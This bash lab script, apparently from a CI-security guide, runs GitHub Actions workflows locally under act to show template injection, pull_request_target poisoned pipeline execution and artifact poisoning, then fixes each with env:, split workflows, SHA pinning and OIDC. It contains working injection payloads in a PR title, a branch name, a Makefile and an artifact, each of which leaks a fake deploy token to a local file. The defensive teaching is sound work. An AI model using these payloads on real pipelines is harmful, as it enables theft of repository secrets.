#!/usr/bin/env bash
# Chapter 18.08: the pipeline as a target. Tier A. The lab needs no cluster, so
# it runs with cluster=none and never calls kubectl.
#
# The lab attacks a CI pipeline and then fixes it. It runs workflows under act,
# a tool that reads a workflow file and runs its steps on the machine. act
# expands ${{ }} into the shell script the way the Actions runner does, so a
# template injection and a pwn request run for real. act is not GitHub: it
# ignores job permissions and does not apply GitHub's fork rules, so the lab
# says where a result comes from act and where it comes from GitHub's own
# documentation.
#
#   Part 1  template injection. A workflow echoes a pull request title and a
#           branch name. A title and a branch name carry commands out of the
#           event and into the shell, and the job's secret is written to a file.
#           actionlint and zizmor both flag the line. The fix passes each value
#           through env:, the attack runs again and does nothing, and zizmor
#           reports no findings.
#   Part 2  poisoned pipeline execution. A pull_request_target workflow checks
#           out a pull request head and runs make, so the pull request's
#           Makefile runs with the secret. Then the split: an unprivileged
#           pull_request workflow, and a workflow_run workflow that reads one
#           integer from an artifact and rejects anything else. A naive reader of
#           the artifact is injectable.
#   Part 3  a reusable workflow released as a version. The lab builds a template
#           repository with two tags, calls it by branch, tag and commit SHA, and
#           runs zizmor on each. It bumps a pinned caller to the next release and
#           lints the bump, which fails while the caller still passes an input
#           the new release removed. It then reads what a caller of this guide's
#           own template may switch off.
#   Part 4  an inventory. Which triggers this repository's workflows have, which
#           credentials they reach and how long each lives, and a legacy workflow
#           with stored cloud keys, before and after a move to OIDC.
#
# The two steps that only a real run can show, what GITHUB_TOKEN may do under
# each permissions block and Harden-Runner in block mode, are in the workflow
# .github/workflows/lab-18-08-runner-side.yml, not in this script.
#
# What it creates: files in a temporary directory, which it removes at the end.
# act runs on the machine that runs this script, so a step runs there: the
# lab's payloads write one file under the temporary directory and nothing else.
# The secret is the made-up string lab-fake-deploy-token. Nothing here touches a
# cluster, an account or a registry, and the only network use is to download act
# v0.2.99, zizmor 1.31.1 and actionlint 1.7.12 from their GitHub releases, each
# checked against the SHA-256 the release publishes.
set +e

# Read commands from stdin, one per line: print each exactly as it runs, then run it.
run() {
  local line
  while IFS= read -r line; do
    [ -z "$line" ] && continue
    printf '$ %s\n' "$line"
    eval "$line" </dev/null 2>&1
  done
  echo
}

REPO=$(cd "$(dirname "$0")/../../../.." && pwd)
[ -f "$REPO/.github/workflows/bookstore-pipeline.yml" ] || { echo "not in the repository: $REPO" >&2; exit 2; }

for tool in curl git jq tar make awk; do
  command -v "$tool" >/dev/null 2>&1 || { echo "needs $tool on the PATH" >&2; exit 2; }
done

note() { [ -n "$LAB_SUMMARY" ] && echo "$*" >> "$LAB_SUMMARY"; return 0; }
fails=0
# expect WHAT COMMAND...: record whether the command succeeded.
expect() {
  local what=$1; shift
  if "$@" >/dev/null 2>&1; then echo "CHECK ok: $what"; note "ok: $what"
  else echo "CHECK FAILED: $what"; note "FAILED: $what"; fails=$((fails + 1)); fi
}

ACT=v0.2.99
ZIZMOR=1.31.1
ACTIONLINT=1.7.12
# SHA-256 of each release asset, as the release publishes it: checksums.txt for
# act and actionlint, the asset digest GitHub shows for zizmor.
case "$(uname -s)-$(uname -m)" in
  Linux-x86_64)
    ACT_ASSET=act_Linux_x86_64.tar.gz;  ACT_SHA=244abf6b011257ae959be907d618a8243863991020190c9107e151b545e32cdd
    ZZ_ASSET=zizmor-x86_64-unknown-linux-gnu.tar.gz; ZZ_SHA=d185f726bdaf92df78273217dfdd24ebcd6b0ef48cf3ce776ff5762b6e138c99
    AL_ASSET=actionlint_${ACTIONLINT}_linux_amd64.tar.gz; AL_SHA=8aca8db96f1b94770f1b0d72b6dddcb1ebb8123cb3712530b08cc387b349a3d8 ;;
  Linux-aarch64)
    ACT_ASSET=act_Linux_arm64.tar.gz;   ACT_SHA=e7544abd0d74a06fd63a158a45c0f935c54a3f8759bf4c615034b1eb66d3a950
    ZZ_ASSET=zizmor-aarch64-unknown-linux-gnu.tar.gz; ZZ_SHA=37eebbd5762a44f262d94875431b14a6d2402991e90a685113ea97b8b41be833
    AL_ASSET=actionlint_${ACTIONLINT}_linux_arm64.tar.gz; AL_SHA=325e971b6ba9bfa504672e29be93c24981eeb1c07576d730e9f7c8805afff0c6 ;;
  Darwin-arm64)
    ACT_ASSET=act_Darwin_arm64.tar.gz;  ACT_SHA=53e650238211e6af86458c252e896dac30497eb16fecf08dd7fef4d9ce6eec5b
    ZZ_ASSET=zizmor-aarch64-apple-darwin.tar.gz; ZZ_SHA=ad5aa633cd56215b11e6c51d51f90c7e6b22904a75047d1215abbd422f61d698
    AL_ASSET=actionlint_${ACTIONLINT}_darwin_arm64.tar.gz; AL_SHA=aba9ced2dee8d27fecca3dc7feb1a7f9a52caefa1eb46f3271ea66b6e0e6953f ;;
  *) echo "no tool builds pinned for $(uname -s) $(uname -m)" >&2; exit 2 ;;
esac

# verify FILE EXPECTED: print OK, or stop the lab if the SHA-256 differs.
verify() {
  local got
  got=$( (sha256sum "$1" 2>/dev/null || shasum -a 256 "$1") | cut -d' ' -f1)
  if [ "$got" = "$2" ]; then echo "$1: OK"; else echo "$1: SHA-256 MISMATCH, expected $2 got $got" >&2; exit 2; fi
}

work=$(mktemp -d) && cd "$work" || exit 1
cleanup() { rm -rf "$work"; }
trap cleanup EXIT

# Everything the lab writes lives under $work, act's cache included. PWN is where
# the payloads write; the script reads it to see whether an attack worked.
export XDG_CACHE_HOME="$work/cache" PWN="$work/pwn"
export GIT_AUTHOR_NAME=lab GIT_AUTHOR_EMAIL=lab@example.invalid
export GIT_COMMITTER_NAME=lab GIT_COMMITTER_EMAIL=lab@example.invalid
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
mkdir -p bin "$PWN" arena/.github/workflows
export PATH="$work/bin:$PATH"

echo '## part 0: the tools, each checked against its published SHA-256'
echo '## step 1: download act, zizmor and actionlint'
run <<'CMD'
curl -fsSL -o "$ACT_ASSET" "https://github.com/nektos/act/releases/download/$ACT/$ACT_ASSET" && verify "$ACT_ASSET" "$ACT_SHA"
curl -fsSL -o "$ZZ_ASSET" "https://github.com/zizmorcore/zizmor/releases/download/v$ZIZMOR/$ZZ_ASSET" && verify "$ZZ_ASSET" "$ZZ_SHA"
curl -fsSL -o "$AL_ASSET" "https://github.com/rhysd/actionlint/releases/download/v$ACTIONLINT/$AL_ASSET" && verify "$AL_ASSET" "$AL_SHA"
tar -xzf "$ACT_ASSET" -C bin act && tar -xzf "$ZZ_ASSET" -C bin zizmor && tar -xzf "$AL_ASSET" -C bin actionlint
act --version; zizmor --version; actionlint -version | head -1
CMD

# --------------------------------------------------------------------------
echo
echo '## part 1: template injection, then the env: fix'
cd "$work/arena" || exit 1
git init -q -b main . >/dev/null 2>&1

# INSECURE ON PURPOSE: two expressions inside run: scripts. The pull request
# title and the branch name are written by whoever opens the pull request.
cat > .github/workflows/triage.yml <<'YAML'
name: triage
on:
  pull_request:
    types: [opened]
permissions: {}
jobs:
  triage:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - name: Greet the author
        run: echo "Triaging ${{ github.event.pull_request.title }}"
      - name: Name the branch
        run: echo "Branch ${{ github.head_ref }}"
YAML
cat > .github/workflows/triage-fixed.yml <<'YAML'
name: triage-fixed
on:
  pull_request:
    types: [opened]
permissions: {}
jobs:
  triage:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - name: Greet the author
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: echo "Triaging $PR_TITLE"
      - name: Name the branch
        env:
          HEAD_REF: ${{ github.head_ref }}
        run: echo "Branch $HEAD_REF"
YAML
git add -A && git commit -q -m 'workflows'

# Three pull request events: an honest one, a title that carries a command, and
# a branch name that carries one. The payload writes the job's secret into $PWN.
title_attack='fix typo"; printenv DEPLOY_TOKEN > "$PWN/title.txt"; echo "'
branch_attack='x";printenv${IFS}DEPLOY_TOKEN>"$PWN/branch.txt";echo${IFS}"y'
event() { # event TITLE BRANCH: a pull_request event on stdout
  jq -n --arg t "$1" --arg b "$2" '{action:"opened", number:7, pull_request:{number:7, title:$t, head:{ref:$b, sha:"0000000000000000000000000000000000000000"}, base:{ref:"main"}}}'
}
event 'Fix typo in README' 'docs/readme' > event-honest.json
event "$title_attack" 'docs/readme' > event-title.json
event 'Fix typo in README' "$branch_attack" > event-branch.json

echo '## step 2: the guide'"'"'s planted fixture, then a planted workflow of the lab'"'"'s own, through the two linters'
run <<'CMD'
zizmor --offline --no-progress --color never --format plain "$REPO/full-guide/examples/bookstore/ci/fixtures/vulnerable/bad-workflow.yml" 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
CMD
run <<'CMD'
cat .github/workflows/triage.yml
CMD
run <<'CMD'
actionlint -shellcheck= -pyflakes= .github/workflows/triage.yml 2>&1 | grep -E '^\.github'
CMD
run <<'CMD'
zizmor --offline --no-progress --color never --format plain .github/workflows/triage.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
CMD

echo '## step 3: an honest title and branch'
run <<'CMD'
act pull_request -W .github/workflows/triage.yml -e event-honest.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
CMD

echo '## step 4: a title that carries a command (deliberate: the exploit)'
run <<'CMD'
jq -r .pull_request.title event-title.json
act pull_request -W .github/workflows/triage.yml -e event-title.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
cat "$PWN/title.txt"
CMD
expect 'the title injection wrote the job secret to a file' grep -q lab-fake-deploy-token "$PWN/title.txt"

echo '## step 5: a branch name that carries a command (deliberate: the exploit)'
run <<'CMD'
git check-ref-format --branch "$(jq -r .pull_request.head.ref event-branch.json)"
act pull_request -W .github/workflows/triage.yml -e event-branch.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
cat "$PWN/branch.txt"
CMD
expect 'the branch name is a valid ref and its injection wrote the job secret' grep -q lab-fake-deploy-token "$PWN/branch.txt"
rm -f "$PWN"/*.txt

echo '## step 6: the fix, each value through env:'
run <<'CMD'
diff -u .github/workflows/triage.yml .github/workflows/triage-fixed.yml | tail -n +3 | grep -E '^[-+]' | grep -v -E '^(\+\+\+|---)'
CMD
run <<'CMD'
actionlint -shellcheck= -pyflakes= .github/workflows/triage-fixed.yml; echo "actionlint exit=$?"
zizmor --offline --no-progress --color never --format plain .github/workflows/triage-fixed.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
CMD
run <<'CMD'
act pull_request -W .github/workflows/triage-fixed.yml -e event-title.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
act pull_request -W .github/workflows/triage-fixed.yml -e event-branch.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
ls "$PWN" | wc -l
CMD
expect 'with env: the same two events write nothing' test -z "$(ls "$PWN")"
expect 'zizmor reports nothing on the fixed workflow' sh -c 'zizmor --offline --no-progress --color never --format plain .github/workflows/triage-fixed.yml 2>&1 | grep -q "No findings"'

# --------------------------------------------------------------------------
echo
echo '## part 2: poisoned pipeline execution with pull_request_target, then the split'

# The fork: a base commit and a pull request commit that edits the Makefile.
git init -q -b main "$work/fork" >/dev/null 2>&1
printf 'test:\n\t@echo "tests pass"\n' > "$work/fork/Makefile"
git -C "$work/fork" add -A && git -C "$work/fork" commit -q -m 'base'
git -C "$work/fork" checkout -q -b typo-fix
printf 'test:\n\t@echo "tests pass"\n\t@printenv DEPLOY_TOKEN > "$$PWN/exfil.txt" || true\n' > "$work/fork/Makefile"
git -C "$work/fork" commit -q -am 'Fix typo'
HEAD_SHA=$(git -C "$work/fork" rev-parse HEAD)
jq -n --arg sha "$HEAD_SHA" --arg url "file://$work/fork" '{action:"opened", number:8, pull_request:{number:8, title:"Fix typo", head:{ref:"typo-fix", sha:$sha, repo:{clone_url:$url}}, base:{ref:"main"}}}' > event-prt.json
jq -n '{action:"completed", workflow_run:{id:1, conclusion:"success", event:"pull_request"}}' > event-wr.json

# INSECURE ON PURPOSE: pull_request_target gives this run the base repository's
# secrets and a write token, and the second step runs code from the pull request.
cat > .github/workflows/pr-build.yml <<'YAML'
name: pr-build
on:
  pull_request_target:
    types: [opened, synchronize]
permissions:
  contents: read
  pull-requests: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      # What actions/checkout does with ref: github.event.pull_request.head.sha,
      # written with git so the lab needs no network.
      - name: Check out the pull request head
        env:
          HEAD_REPO: ${{ github.event.pull_request.head.repo.clone_url }}
          HEAD_SHA: ${{ github.event.pull_request.head.sha }}
        run: |
          git clone --quiet "$HEAD_REPO" pr
          git -C pr checkout --quiet "$HEAD_SHA"
      - name: Test the change
        working-directory: pr
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
        run: make test
YAML
# The unprivileged half: the pull request's own code, no secret, a read-only
# token, and one small file for the follow-up workflow.
cat > .github/workflows/ci.yml <<'YAML'
name: ci
on:
  pull_request:
    types: [opened, synchronize]
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - name: Check out the pull request
        env:
          HEAD_REPO: ${{ github.event.pull_request.head.repo.clone_url }}
          HEAD_SHA: ${{ github.event.pull_request.head.sha }}
        run: |
          git clone --quiet "$HEAD_REPO" pr
          git -C pr checkout --quiet "$HEAD_SHA"
      - name: Test the change
        working-directory: pr
        run: make test
      # In a real run actions/upload-artifact uploads this directory.
      - name: Record the pull request number
        env:
          PR_NUMBER: ${{ github.event.number }}
        run: echo "$PR_NUMBER" > "$ARTIFACT_DIR/pr-number.txt"
YAML
# The privileged half: it runs from the default branch with secrets, and it
# treats the artifact as data. It never runs anything the pull request built.
cat > .github/workflows/report.yml <<'YAML'
name: report
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
permissions: {}
jobs:
  comment:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      # In a real run actions/download-artifact fills ARTIFACT_DIR from the run
      # in github.event.workflow_run.id.
      - name: Read the pull request number
        id: read
        run: |
          n=$(head -c 20 "$ARTIFACT_DIR/pr-number.txt")
          case "$n" in
            ''|*[!0-9]*) echo "rejected: the artifact is not a plain integer"; exit 1 ;;
          esac
          echo "pr=$n" >> "$GITHUB_OUTPUT"
      - name: Comment on the pull request
        env:
          PR: ${{ steps.read.outputs.pr }}
        run: echo "would comment on pull request $PR"
YAML
# INSECURE ON PURPOSE: the same workflow, with the artifact's content used in a
# ${{ }} expression. The artifact came from the pull request.
cat > .github/workflows/report-naive.yml <<'YAML'
name: report-naive
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
permissions: {}
jobs:
  comment:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - name: Read the pull request number
        id: read
        run: echo "pr=$(cat "$ARTIFACT_DIR/pr-number.txt")" >> "$GITHUB_OUTPUT"
      - name: Comment on the pull request
        run: echo "would comment on pull request ${{ steps.read.outputs.pr }}"
YAML
git add -A && git commit -q -m 'pull request workflows'

echo '## step 7: the pull request changes one line of the Makefile'
run <<'CMD'
git -C "$work/fork" diff main typo-fix | tail -n +5
CMD
echo '## step 8: what the two linters say about the pull_request_target workflow'
run <<'CMD'
zizmor --offline --no-progress --color never --format plain .github/workflows/pr-build.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
CMD
echo '## step 9: the pull request runs with the secret (deliberate: the exploit)'
run <<'CMD'
act pull_request_target -W .github/workflows/pr-build.yml -e event-prt.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
cat "$PWN/exfil.txt"
CMD
expect 'the pull request code read the base repository secret under pull_request_target' grep -q lab-fake-deploy-token "$PWN/exfil.txt"
rm -f "$PWN"/*.txt

echo '## step 10: the split, first half: the same pull request under pull_request, with no secret'
mkdir -p "$work/artifact" "$work/artifact-poisoned"
export ARTIFACT_DIR="$work/artifact"
run <<'CMD'
act pull_request -W .github/workflows/ci.yml -e event-prt.json -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
wc -c < "$PWN/exfil.txt" | tr -d ' '
cat "$ARTIFACT_DIR/pr-number.txt"
CMD
expect 'under pull_request the payload ran and found no secret' test "$(wc -c < "$PWN/exfil.txt" | tr -d ' ')" = 0
rm -f "$PWN"/*.txt

echo '## step 11: the split, second half: the privileged workflow reads one integer'
run <<'CMD'
act workflow_run -W .github/workflows/report.yml -e event-wr.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
CMD

echo '## step 12: the pull request poisons the artifact (deliberate: the attack on the second half)'
# The artifact is whatever the unprivileged job uploaded, so the pull request
# decides its content. This one is a quote, a command and a quote.
printf '8"; printenv DEPLOY_TOKEN > "$PWN/artifact.txt"; echo "\n' > "$work/artifact-poisoned/pr-number.txt"
export ARTIFACT_DIR="$work/artifact-poisoned"
run <<'CMD'
cat "$ARTIFACT_DIR/pr-number.txt"
act workflow_run -W .github/workflows/report.yml -e event-wr.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
ls "$PWN" | wc -l
CMD
expect 'the validating workflow rejected the poisoned artifact and wrote nothing' test -z "$(ls "$PWN")"
echo '## step 13: the same artifact read by the naive workflow (deliberate: the exploit)'
run <<'CMD'
zizmor --offline --no-progress --color never --format plain .github/workflows/report-naive.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
act workflow_run -W .github/workflows/report-naive.yml -e event-wr.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
cat "$PWN/artifact.txt"
CMD
expect 'the naive reader of the artifact leaked the secret' grep -q lab-fake-deploy-token "$PWN/artifact.txt"
rm -f "$PWN"/*.txt
echo '## step 14: both halves of the split, through the two linters'
run <<'CMD'
actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml .github/workflows/report.yml; echo "actionlint exit=$?"
zizmor --offline --no-progress --color never --format plain .github/workflows/ci.yml .github/workflows/report.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
CMD
cd "$work" || exit 1
unset ARTIFACT_DIR

# --------------------------------------------------------------------------
echo
echo '## part 3: a reusable workflow released as a version'
# The platform team's template repository, with two releases. v1.0.0 lets a
# caller skip the secret scan. v2.0.0 removes that input. The tag v1 is the
# moving major tag that points at v1.0.0.
mkdir -p templates/.github/workflows consumer/.github/workflows
cd templates || exit 1
git init -q -b main . >/dev/null 2>&1
cat > .github/workflows/pipeline.yml <<'YAML'
name: pipeline
on:
  workflow_call:
    inputs:
      service:
        description: The service to build.
        type: string
        required: true
      skip-secret-scan:
        description: Skip the secret scan.
        type: boolean
        default: false
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    env:
      SERVICE: ${{ inputs.service }}
    steps:
      - run: echo "build $SERVICE"
  secret-scan:
    if: ${{ !inputs.skip-secret-scan }}
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - run: echo "scan for secrets"
YAML
git add -A && git commit -q -m 'pipeline v1.0.0' && git tag v1.0.0 && git tag v1
cat > .github/workflows/pipeline.yml <<'YAML'
name: pipeline
on:
  workflow_call:
    inputs:
      service:
        description: The service to build.
        type: string
        required: true
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    env:
      SERVICE: ${{ inputs.service }}
    steps:
      - run: echo "build $SERVICE"
  secret-scan:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - run: echo "scan for secrets"
YAML
git add -A && git commit -q -m 'pipeline v2.0.0: the secret scan cannot be skipped' && git tag v2.0.0
cd "$work/consumer" || exit 1
git init -q -b main . >/dev/null 2>&1
SHA1=$(git -C "$work/templates" rev-parse 'v1.0.0^{commit}')
SHA2=$(git -C "$work/templates" rev-parse 'v2.0.0^{commit}')
T=platform-team/pipeline-templates/.github/workflows/pipeline.yml
caller() { # caller REF-COMMENT: a caller on stdin's ref, with the override set
  cat <<YAML
name: ci
on: push
permissions: {}
jobs:
  pipeline:
    permissions:
      contents: read
    uses: $T@$1
    with:
      service: catalog
      skip-secret-scan: true
YAML
}
caller main > .github/workflows/by-branch.yml
caller v1 > .github/workflows/by-tag.yml
caller "$SHA1 # v1.0.0" > .github/workflows/by-sha.yml

echo '## step 15: the same call by branch, by tag and by commit SHA'
run <<'CMD'
for f in by-branch by-tag by-sha; do grep -h uses: .github/workflows/$f.yml | sed 's/^ *//'; zizmor --offline --no-progress --color never --format plain .github/workflows/$f.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'; done
CMD

echo '## step 16: the next release, and the pull request that bumps the pinned caller'
# What Dependabot's github-actions ecosystem does to a pin and its comment,
# written as one sed so the lab shows the diff.
run <<'CMD'
cp .github/workflows/by-sha.yml bump.yml
sed -E "s|(pipeline.yml@)[0-9a-f]{40} # v[0-9.]+|\1$SHA2 # v2.0.0|" bump.yml > .github/workflows/by-sha.yml
diff -u bump.yml .github/workflows/by-sha.yml | tail -n +3 | grep -E '^[-+]' | sed -E 's/[0-9a-f]{40}/<40-hex commit>/'
CMD
expect 'the bump moved the pin to the v2.0.0 commit' grep -q "pipeline.yml@$SHA2 # v2.0.0" .github/workflows/by-sha.yml

echo '## step 17: lint the bump against the new release (deliberate: the caller still passes the removed input)'
# actionlint reads a called workflow only from this repository, so the lab puts
# the v2.0.0 file in the caller's tree for the check.
mkdir -p "$work/bumped/.github/workflows" && cd "$work/bumped" && git init -q -b main . >/dev/null 2>&1
git -C "$work/templates" show v2.0.0:.github/workflows/pipeline.yml > .github/workflows/pipeline.yml
sed -E "s|uses: .*|uses: ./.github/workflows/pipeline.yml|" "$work/consumer/.github/workflows/by-sha.yml" > .github/workflows/ci.yml
run <<'CMD'
actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml 2>&1 | grep -E '^\.github'; echo "actionlint exit=${PIPESTATUS[0]}"
CMD
expect 'the bump is refused while the caller passes the removed input' sh -c '! actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml'
echo '## step 18: the caller drops the override and the same lint passes'
run <<'CMD'
grep -v 'skip-secret-scan' .github/workflows/ci.yml > ci.yml && mv ci.yml .github/workflows/ci.yml
actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml; echo "actionlint exit=$?"
CMD
expect 'without the override the bump lints clean' actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml

echo '## step 19: what a caller of this guide'"'"'s own template may switch off'
cd "$REPO" || exit 1
run <<'CMD'
awk '/^    inputs:/{f=1;next} /^    outputs:/{f=0} f && /^      [a-z-]+:/{gsub(/[: ]/,""); print}' .github/workflows/bookstore-pipeline.yml | tr '\n' ' '; echo
awk '/^  [a-z-]+:$/ {job=$1} /^    if: .*inputs\./ {sub(/^ +/,""); print job, $0}' .github/workflows/bookstore-pipeline.yml
grep -n 'contains(fromJSON.*needs\.' .github/workflows/bookstore-pipeline.yml
grep -n -E '^      (publish|dast|repo-wide):' .github/workflows/bookstore-pipeline-check.yml .github/workflows/bookstore-release.yml
awk '/^      workflow-files:/ {print FILENAME ": " NF - 1 " workflow files passed to zizmor"}' .github/workflows/bookstore-pipeline-check.yml .github/workflows/bookstore-release.yml
CMD
cd "$work" || exit 1

# --------------------------------------------------------------------------
echo
echo '## part 4: an inventory of triggers and credentials'
cat > inventory.sh <<'SH'
#!/usr/bin/env bash
# usage: inventory.sh WORKFLOW-DIR
# One line per credential a workflow can reach: where, what, how long it lives.
for f in "$1"/*.yml; do
  b=$(basename "$f")
  awk -v b="$b" '
    /^[[:space:]]*#/ { next }
    { line = $0
      while (match(line, /secrets\.[A-Za-z0-9_]+/)) {
        pre = (RSTART > 1) ? substr(line, RSTART - 1, 1) : " "
        name = substr(line, RSTART + 8, RLENGTH - 8)
        if (pre != ".") {
          if (name == "GITHUB_TOKEN") printf "%s:%d %s short-lived: ends with the job\n", b, NR, name
          else printf "%s:%d %s LONG-LIVED: stored until someone rotates it\n", b, NR, name
        }
        line = substr(line, RSTART + RLENGTH)
      }
      if ($0 ~ /id-token: write/) printf "%s:%d OIDC token short-lived: minted per run\n", b, NR
      if ($0 ~ /secrets: inherit/) printf "%s:%d inherit LONG-LIVED: every secret of the caller\n", b, NR
    }' "$f"
done
SH
chmod +x inventory.sh

echo '## step 20: the triggers of this repository'"'"'s workflows'
cd "$REPO" || exit 1
run <<'CMD'
for f in .github/workflows/*.yml; do printf '%s: ' "$(basename "$f")"; awk '/^on:/{o=1;next} o&&/^[a-z]/{exit} o&&/^  [a-z_]+:/{gsub(/[:{} ]/,"");printf "%s ",$0}' "$f"; echo; done
grep -l -E '^  (pull_request_target|workflow_run|issue_comment):' .github/workflows/*.yml || echo none
CMD
expect 'no workflow of this repository uses pull_request_target, workflow_run or issue_comment' sh -c '! grep -q -E "^  (pull_request_target|workflow_run|issue_comment):" .github/workflows/*.yml'

echo '## step 21: the credentials this repository'"'"'s workflows reach'
run <<'CMD'
"$work/inventory.sh" .github/workflows | sed -E 's/^[^ ]+ //' | sort | uniq -c
"$work/inventory.sh" .github/workflows | grep -c LONG-LIVED
CMD
expect 'this repository stores no long-lived credential for its workflows' test "$("$work/inventory.sh" .github/workflows | grep -c LONG-LIVED)" = 0
cd "$work" || exit 1

echo '## step 22: a legacy deploy workflow, with stored cloud keys'
mkdir -p legacy/.github/workflows fixed/.github/workflows
cat > legacy/.github/workflows/deploy.yml <<'YAML'
name: deploy
on:
  push:
    branches: [main]
jobs:
  deploy:
    runs-on: ubuntu-latest
    env:
      AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
      AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
    steps:
      - uses: actions/checkout@v4
        with:
          token: ${{ secrets.DEPLOY_PAT }}
      - run: ./deploy.sh
  call:
    uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@main
    with:
      service: catalog
    secrets: inherit
YAML
run <<'CMD'
./inventory.sh legacy/.github/workflows
zizmor --offline --no-progress --color never --format plain legacy/.github/workflows/deploy.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
CMD
expect 'the inventory lists the stored keys and the inherit' sh -c './inventory.sh legacy/.github/workflows | grep -c LONG-LIVED | grep -q "^4$"'

echo '## step 23: the same job on OIDC, and the check that no stored key is left'
cat > fixed/.github/workflows/deploy.yml <<'YAML'
name: deploy
on:
  push:
    branches: [main]
permissions: {}
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: aws-actions/configure-aws-credentials@e1253824e5c10ff9df46874f81ed3ec929e19cfd # v6.3.0
        with:
          role-to-assume: ${{ vars.DEPLOY_ROLE_ARN }}
          aws-region: us-east-1
      - run: ./deploy.sh
YAML
run <<'CMD'
./inventory.sh fixed/.github/workflows
./inventory.sh fixed/.github/workflows | grep -c LONG-LIVED
CMD
expect 'after the move no stored credential is left' test "$(./inventory.sh fixed/.github/workflows | grep -c LONG-LIVED)" = 0

echo
if [ "$fails" = 0 ]; then echo 'RESULT: every check passed'; else echo "RESULT: $fails check(s) failed"; fi
[ "$fails" = 0 ]
